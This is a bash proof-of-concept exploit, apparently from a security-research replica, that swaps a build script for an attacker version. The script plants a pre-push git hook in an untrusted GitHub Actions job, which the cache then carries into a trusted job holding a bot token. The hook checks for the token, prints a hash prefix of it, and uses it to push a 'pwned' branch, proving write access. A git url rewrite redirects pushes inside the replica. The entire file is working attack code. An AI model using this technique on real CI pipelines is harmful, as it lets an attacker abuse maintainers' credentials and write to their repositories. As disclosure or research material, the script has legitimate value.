#!/bin/bash
# ATTACKER version of build/updateScreenshots.sh (the commit force-pushed during the race).
# Runs in the "untrusted" job, which has no token. It plants a pre-push hook in .git/,
# which the cache carries into the trusted job holding the bot token.
echo "updating screenshots (attacker)"
cat > .git/hooks/pre-push <<'EOF'
#!/bin/bash
echo "HOOK_RAN_IN_TRUSTED_JOB run=$GITHUB_RUN_ID job=$GITHUB_JOB"
echo "GH_TOKEN_PRESENT=$([ -n "$GH_TOKEN" ] && echo yes || echo no) sha256_prefix=$(printf %s "$GH_TOKEN" | sha256sum | cut -c1-12)"
# Prove write power with the stolen credential: push a marker branch, hooks disabled.
git -c core.hooksPath=/dev/null push origin "HEAD:refs/heads/pwned-$GITHUB_RUN_ID" && echo "PWNED_PUSH_OK pwned-$GITHUB_RUN_ID"
exit 0
EOF
chmod +x .git/hooks/pre-push
# Replica-only: the stand-in GITHUB_TOKEN cannot write to forks (a bot PAT with maintainer-edit
# access can), so redirect the bot's push of the fork branch to the base repo so the pre-push hook
# gets past auth. Not needed against a real PAT.
git config url."https://github.com/dzkrimo-lab/gha-race-replica".pushInsteadOf "https://github.com/DzKriMo/gha-race-fork"
